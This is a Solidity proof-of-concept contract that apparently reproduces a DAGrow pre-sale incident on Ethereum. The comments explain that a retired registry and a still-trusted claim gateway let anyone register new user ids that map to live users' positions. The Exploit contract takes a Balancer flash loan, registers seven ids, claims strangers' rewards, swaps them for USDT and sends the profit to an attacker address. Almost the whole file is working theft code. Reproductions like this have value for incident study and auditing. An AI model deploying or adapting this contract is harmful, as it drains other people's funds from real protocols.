// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

// Playground reproduction of the 2026-12-25 DAGrow incident (Ethereum).
// Same calls as the Foundry suite, with no cheats: a no-fee Balancer V2 flash loan
// supplies the 350 USDT of registration fees, so the contract starts empty and the
// USDT left after the loan is repaid is the profit.
//
// DAGrow numbers its users 1,2,3,… and the pre-sale ledger stores every position and
// its rewards under that number. The project moved to a new registry but left two
// pieces of the old deployment switched on: anyone could still register in the OLD
// registry for 50 USDT, and the OLD claim gateway was still whitelisted in the ledger.
// claimAllRewards(nftId) asks the OLD registry who the caller is, then tells the ledger
// to pay that user id's rewards to the caller — the ledger trusts the gateway and never
// checks the caller against the position owner. The next id the old registry hands out
// (619+) is, in the ledger, a LIVE user's position. Registering there and claiming lets
// the attacker take strangers' pre-sale rewards.

interface IDAGrowToken {
    function balanceOf(address account) external view returns (uint256);
    // Declared without a return value so the same interface fits USDT, which returns nothing.
    function transfer(address to, uint256 amount) external;
    function approve(address spender, uint256 amount) external;
}

interface IDAGrowRegistry {
    struct UserData {
        uint256 userId;
        address userAddress;
        uint256 nftId;
        uint256 fuel;
        string customName;
    }

    function userCounter() external view returns (uint256);
    function getUserById(uint256 userId) external view returns (UserData memory);
}

interface IDAGrowRegistration {
    function registrationFee() external view returns (uint256);
    function regUser(string calldata referrer, string calldata name) external;
}

interface IDAGrowClaimGateway {
    function claimAllRewards(uint256 nftId) external;
}

interface IDAGrowPool {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IDAGrowBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    IDAGrowToken constant USDT = IDAGrowToken(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IDAGrowToken constant DAGR = IDAGrowToken(0xFD06F2eA2A769A7698e3A5eF4a42A41A2cC0d4B9);
    IDAGrowRegistry constant OLD_REGISTRY = IDAGrowRegistry(0x44B06701971637EB4F748FF543472b91fE8c19B1);
    IDAGrowRegistration constant REGISTRATION = IDAGrowRegistration(0x69B50BcAc8Ac32016ed437dE7C64472f50FCAAF3);
    IDAGrowClaimGateway constant GATEWAY = IDAGrowClaimGateway(0xA50C34eD2C7D373f5F0B55aB0e3ec1D244AA96eB);
    IDAGrowPool constant POOL = IDAGrowPool(0x9fC2038b773bDe9E44fDaBA0e5093647f53C5105);
    IDAGrowBalancerVault constant BALANCER = IDAGrowBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    uint256 constant REGISTRATIONS = 7;

    function run() external payable {
        // Step 1: borrow the seven registration fees (350 USDT) from Balancer, no fee.
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(USDT);
        amounts[0] = REGISTRATIONS * REGISTRATION.registrationFee();
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        USDT.transfer(ATTACKER, USDT.balanceOf(address(this)));
    }

    // Balancer V2 flash loan callback (no fee).
    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        require(msg.sender == address(BALANCER), "only Balancer");
        USDT.approve(address(REGISTRATION), type(uint256).max);

        for (uint256 i; i < REGISTRATIONS; i++) {
            // Step 2: become the next user of the retired registry (ids 619+).
            // "dagrow" is the referral code of user 1. Names must be unused.
            REGISTRATION.regUser("dagrow", string(abi.encodePacked("poc", bytes1(uint8(0x30 + i)))));
            uint256 nftId = OLD_REGISTRY.getUserById(OLD_REGISTRY.userCounter()).nftId;
            // Step 3: VULN — claim the rewards the ledger keeps under that id. The ledger
            //         trusts the gateway and never checks the caller against the owner, so
            //         a LIVE user's pre-sale rewards are paid to the attacker.
            GATEWAY.claimAllRewards(nftId);
        }

        // Step 4: sell the stolen DAGR for USDT in the project's pool (5% fee kept in DAGR).
        uint256 dagr = DAGR.balanceOf(address(this));
        DAGR.approve(address(POOL), dagr);
        address[] memory path = new address[](2);
        path[0] = address(DAGR);
        path[1] = address(USDT);
        POOL.swapExactTokensForTokens(dagr, 0, path, address(this), block.timestamp);

        // Step 5: repay Balancer. The remaining ~1,104 USDT is profit.
        USDT.transfer(address(BALANCER), amounts[0]);
    }
}
